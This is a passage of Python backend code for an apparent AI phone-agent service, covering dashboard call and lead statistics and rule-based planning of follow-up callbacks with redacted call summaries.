                # it in the session's TimeZone, so `+ interval '5:30'` is only IST on a
                # database that happens to be set to UTC (same fix as performance.py).
                "  count(*) FILTER ("
                f"     WHERE {IST_HOUR_SQL} < 9 OR {IST_HOUR_SQL} >= 21"
                "  ) AS after_hours, "
                "  count(*) FILTER (WHERE status = ANY(:connected)) AS connected, "
                "  count(*) FILTER (WHERE status = ANY(:not_connected)) AS not_connected "
                f"FROM calls c WHERE started_at >= :since AND {REAL_CALL_SQL}"
            ),
            {
                "since": since_7d,
                "connected": list(DAILY_CALL_CLASSES["completed"]),
                "not_connected": [
                    *DAILY_CALL_CLASSES["no_answer"],
                    *DAILY_CALL_CLASSES["failed"],
                ],
            },
        )
    ).first()

    # The week before, for the "more than the week before" comparisons. Its own statement
    # because the main one's window IS its WHERE clause (D-215); this one is bounded the
    # same way, one week earlier, so `ix_calls_tenant_started` serves both.
    since_14d = since_7d - timedelta(days=7)
    calls_prev = (
        await session.execute(
            text(
                "SELECT count(*) FROM calls c WHERE started_at >= :start AND started_at < :end "
                f"AND {REAL_CALL_SQL}"
            ),
            {"start": since_14d, "end": since_7d},
        )
    ).scalar_one()

    sentiment = (
        await session.execute(
            text(
                "SELECT sentiment, count(*) FROM calls c WHERE sentiment IS NOT NULL "
                f"AND started_at >= :since AND {REAL_CALL_SQL} GROUP BY sentiment"
            ),
            {"since": since_7d},
        )
    ).all()
    outcome = (
        await session.execute(
            text(
                "SELECT outcome_tag, count(*) FROM calls c WHERE outcome_tag IS NOT NULL "
                f"AND started_at >= :since AND {REAL_CALL_SQL} GROUP BY outcome_tag"
            ),
            {"since": since_7d},
        )
    ).all()
    # New leads are people who BECAME a lead in the window (`crm/lead_definition`), not
    # contact rows created in it: every person called gets a row.
    leads = (
        await session.execute(
            text(
                "SELECT count(*) FILTER (WHERE bl.became_lead_at >= :since) AS new_leads, "
                "count(*) FILTER (WHERE bl.status = 'hot') AS hot_open, "
                "count(*) FILTER (WHERE bl.became_lead_at >= :prev "
                "AND bl.became_lead_at < :since) AS prev "
                f"FROM {BECAME_LEADS_SQL} AS bl"
            ),
            {"since": since_7d, "prev": since_14d},
        )
    ).first()
    daily = (
        await session.execute(
            text(_DAILY_7D_SQL),
            {f"class_{name}": list(statuses) for name, statuses in DAILY_CALL_CLASSES.items()},
        )
    ).all()
    # `spend_state` holds ONE row per tenant (PK `tenant_id`), stamped with the billing
    # month its counters belong to and reset by the meter on rollover — so "minutes used
    # this month" is a question about the stamp as much as about the number. This tile
    # carried a copy of the query with no month predicate, which is the pre-fix reader
    # the gate, the admin directory and the health panel have all since dropped: an
    # outbound-only tenant that has not metered yet in the new month was shown LAST
    # month's minutes as this month's usage — on the dashboard, beside a call count that
    # correctly said zero.
    #
    # `read_spend_counters` is the ONE month-aware reader (`billing/caps.py`), and a
    # stale or absent row reads as zero there rather than as null: "we have no counter"
    # and "the counter says nothing was used" are the same fact to a client, and this
    # field has always been a number when a row existed.
    counters = await read_spend_counters(session, tenant_id=await session_tenant(session))

    # One cheap existence check decides which definition the tile is entitled to. It is
    # asked of the business profile rather than inferred from the count above, because "no
    # hours" and "hours are recorded and nothing fell outside them" are different facts
    # that both produce zero.
    has_hours = bool(
        (
            await session.execute(
                text("SELECT 1 FROM business_profiles WHERE hours <> '{}'::jsonb LIMIT 1")
            )
        ).scalar()
    )
    if has_hours:
        after_hours = await count_after_hours_calls(session, since=since_7d)
        after_hours_basis: Literal["business_hours", "default_window"] = "business_hours"
    else:
        after_hours = int(counts.after_hours or 0) if counts else 0
        after_hours_basis = "default_window"

    return DashboardOut(
        # The chart's today bucket, so the tile and the bar beside it are one count: a call
        # is filed under `lens.CALL_AT` (connected, else placed), as the call log's day
        # filter files it. Counted on `started_at` alone, a dial that failed before ringing
        # was in today's bar and its "missed" link but not in "Calls today".
        calls_today=int(daily[-1].total) if daily else 0,
        calls_7d=int(counts.calls_7d or 0) if counts else 0,
        avg_duration_s_7d=(
            int(counts.avg_duration) if counts and counts.avg_duration is not None else None
        ),
        after_hours_captured_7d=after_hours,
        after_hours_basis=after_hours_basis,
        sentiment_split={row[0]: int(row[1]) for row in sentiment},
        outcome_split={row[0]: int(row[1]) for row in outcome},
        leads_new_7d=int(leads[0] or 0) if leads else 0,
        hot_leads_open=int(leads[1] or 0) if leads else 0,
        calls_prev_7d=int(calls_prev or 0),
        calls_connected_7d=int(counts.connected or 0) if counts else 0,
        calls_not_connected_7d=int(counts.not_connected or 0) if counts else 0,
        leads_new_prev_7d=int(leads[2] or 0) if leads else 0,
        minutes_used_month=counters.minutes_used,
        # Named columns rather than positional: six of them, and a chart that swaps
        # `failed` for `no_answer` is wrong in a way nobody reading it would notice.
        daily_7d=[
            DashboardDayOut(
                ist_date=row.ist_date,
                total=int(row.total),
                completed=int(row.completed),
                no_answer=int(row.no_answer),
                failed=int(row.failed),
                in_flight=int(row.in_flight),
            )
            for row in daily
        ],
    )


# D-21 M2: a callback is a call whose reason is another call. Both numbers below are
# deliberately conservative, and both are about the person being rung rather than about
# us: three chained callbacks is already a robot that has phoned someone three times
# about one enquiry, and a follow-up a fortnight later is a cold call wearing a
# follow-up's clothes.
MAX_CALLBACK_DEPTH = 2
CALLBACK_WINDOW_DAYS = 7
# Outcomes a follow-up makes sense for. `answered` is excluded on purpose: the whole
# point of recording an outcome is that we then act differently on it. `call_back_booked`
# is excluded because the call back IS the follow-up and `plan_callback` says when it is.
CALLBACK_OUTCOMES: tuple[OutcomeTag, ...] = ("needs_you", "hung_up_early", "missed")
#: A test call is never called back: the person rung is the owner.
CALLBACK_TEST_CALL_RULE: Final = "callback_test_call"
CALLBACK_STATUSES: tuple[CallStatus, ...] = ("no_answer", "busy", "voicemail", "completed")


@dataclass(frozen=True, slots=True)
class CallbackPlan:
    """Everything the dispatch needs, plus the reason it is allowed."""

    lead_id: UUID
    agent_id: UUID
    phone_e164: str
    lead_name: str | None
    context_note: str
    depth: int


async def plan_callback(session: AsyncSession, call_id: UUID) -> CallbackPlan:
    """Decide whether this call may be followed up, and with what context.

    Refuses by NAMED rule rather than a bare 422, for the same reason the campaign
    launch gate does: the button needs to explain itself (SURFACES §2b).

    The context handed to the agent is OUR summary, never the transcript. A transcript
    is the most sensitive artefact we hold; a summary is what a human colleague would
    be told before picking up the phone, and it is what the extraction step already
    produced and the client already reads.

    REDACTED, and this one leaves the building twice. The note is rendered into the
    outbound agent's prompt, so it goes to the engine as text and can then come out of
    the AI's mouth on the phone: an unredacted summary is how a follow-up call ends up
    reading a caller's own Aadhaar back to them. SEC-COMP §4 puts redaction before
    anything transcript-derived leaves us, and the two other outbound uses of this
    column — the `call.completed` webhook and the hot-lead notification — already do
    this. Nothing worth saying to the agent is lost: the person it is about to ring is
    the person whose number would have been in there.
    """
    row = (
        await session.execute(
            text(
                "SELECT c.lead_id, c.agent_id, c.status, c.outcome_tag, c.summary, "
                "  (c.trial_call OR c.paid_test_call), "
                "  c.created_at, c.callback_of_call_id, l.phone_e164, l.name, a.direction "
                "FROM calls c "
                "LEFT JOIN leads l ON l.id = c.lead_id "
                "JOIN agents a ON a.id = c.agent_id "
                "WHERE c.id = :cid"
            ),
            {"cid": call_id},
        )
    ).first()
    if row is None:
        raise ProblemError.not_found("Call")
    (
        lead_id,
        agent_id,
        status,
        outcome,
        summary,
        test_call,
        created_at,
        parent,
        phone,
        lead_name,
        direction,
    ) = row

    # The owner ringing their own agent: there is nobody to follow up, and the dial gate's
    # reason for a real call back ("not working anywhere that can place this call") read as
    # a fault on the test call's page.
    if test_call:
        raise ProblemError.business_rule(
            CALLBACK_TEST_CALL_RULE, "This was a test call, so there is no one to call back."
        )
    # THE BOOKED CALL BACK IS READ FIRST (F-4): a call that ended with one is followed up
    # by it, and the panel says so — when it is due, or why it could not be placed.
    owed = await _refuse_when_call_back_booked(session, call_id)
    if lead_id is None or phone is None:
        raise ProblemError.business_rule(
            "callback_no_lead",
            "This call is not linked to a lead, so there is no one to call back.",
        )
    if status not in CALLBACK_STATUSES:
        raise ProblemError.business_rule(
            "callback_call_unfinished",
            "This call has not finished yet.",
            remediation="Wait for the call to end, then try again.",
        )
    current = normalise_outcome(outcome)
    if (
        status == "completed"
        and not owed
        and current is not None
        and current not in CALLBACK_OUTCOMES
    ):
        raise ProblemError.business_rule(
            "callback_not_needed",
            _NOT_NEEDED_REASON.get(current, "This call needs no call-back."),
        )
    if direction == "inbound":
        # The agent that ANSWERS is not necessarily configured to place calls, and
        # dispatching through it would fail at the gate anyway — say so here instead.
        raise ProblemError.business_rule(
            "callback_agent_inbound_only",
            "This agent only answers calls; it cannot place a callback.",
        )

    age_days = (datetime.now(UTC) - created_at).days if created_at else 0
    if age_days > CALLBACK_WINDOW_DAYS:
        raise ProblemError.business_rule(
            "callback_too_old",
            f"This call was {age_days} days ago; a call-back now would read as a cold call.",
            remediation="Call the lead directly from the Leads table instead.",
        )

    depth = 0
    cursor = parent
    while cursor is not None and depth < 10:
        depth += 1
        cursor = (
            await session.execute(
                text("SELECT callback_of_call_id FROM calls WHERE id = :cid"), {"cid": cursor}
            )
        ).scalar()
    if depth >= MAX_CALLBACK_DEPTH:
        raise ProblemError.business_rule(
            "callback_chain_exhausted",
            "We have already called back twice on this conversation.",
            remediation="A person should make the next call.",
        )

    safe_summary = redacted_summary(str(summary).strip()) if summary else None
    note = (
        f"This is a follow-up to an earlier call. What happened last time: {safe_summary}"
        if safe_summary
        else "This is a follow-up to an earlier call that ended without a resolution."
    )
    return CallbackPlan(
        lead_id=UUID(str(lead_id)),
        agent_id=UUID(str(agent_id)),
        phone_e164=str(phone),
        lead_name=lead_name,
        context_note=note,
        depth=depth,
    )


#: Why a call-back is not offered, per outcome, in the client's words.
_NOT_NEEDED_REASON: dict[str, str] = {
    "answered": "The agent dealt with this call, so no call-back is due.",
    "transferred": "This call was handed to a person on your team, so no call-back is due.",
}


async def _refuse_when_call_back_booked(session: AsyncSession, call_id: UUID) -> bool:
    """Refuse a second follow-up while a call back booked on this call is still to come or
    was placed, naming its time in IST. True when one was booked and did NOT go out
    (refused, missed, failed, or called off): a follow-up is offered whatever the outcome
    says, because a person who called the booking off may be about to ring instead."""
    booked = (
        await session.execute(
            text(
                "SELECT s.requested_at, s.status, s.last_refusal_reason FROM scheduled_callbacks s "
                "WHERE s.source_call_id = :cid ORDER BY s.booked_at DESC, s.id DESC LIMIT 1"
            ),
            {"cid": call_id},
        )
    ).first()
    if booked is None:
        return False
    due_at, cb_status, _reason = booked
    when = due_at.astimezone(IST).strftime("%d %b at %H:%M") if due_at else "the agreed time"
    if cb_status in ("scheduled", "dialing"):
        raise ProblemError.business_rule(
            "callback_already_booked",
            f"A call back is already booked for {when} (IST). It will be placed then.",
            remediation="Cancel it first if you want to call now.",
        )
    if cb_status == "completed":
        raise ProblemError.business_rule(
            "callback_already_placed",
            f"The call back booked for {when} (IST) has been placed.",
        )
    return cb_status in ("refused", "missed", "failed", "cancelled")


__all__ = [
    "CALLBACK_OUTCOMES",
    "DAILY_CALL_CLASSES",
    "DASHBOARD_DAYS",
    "FACET_QUERY_COST_MS",
    "FACET_RAIL_BUDGET_MS",
    "LEAD_STATUSES",
    "MAX_CALLBACK_DEPTH",
    "MAX_EXPORT_ROWS",
    "MAX_FACET_FIELDS",
    "MAX_FACET_VALUES",
    "MAX_LEAD_GROUPS",
    "MAX_PAGE",
    "MAX_TIMELINE_PAGE",
    "AssigneeChange",
    "CallbackPlan",
    "Facet",
    "FacetSet",
    "FacetValue",
    "FieldFilters",
    "LeadExport",
    "LeadGroupBy",
    "LeadGroups",
    "LeadPage",
    "RecordingRef",
    "dashboard",
    "emit_lead_created",
    "emit_lead_updated",
    "export_leads_csv",
    "get_call",
    "get_lead",
    "lead_columns",
    "lead_facets",
    "lead_groups",
    "lead_phone",
    "lead_timeline",
    "leads_ranked_by_id",
    "list_calls",
    "list_leads",
    "list_leads_page",
    "plan_callback",
    "recording_ref_for",
    "redacted_summary",
    "set_lead_name",
    "update_lead",
]
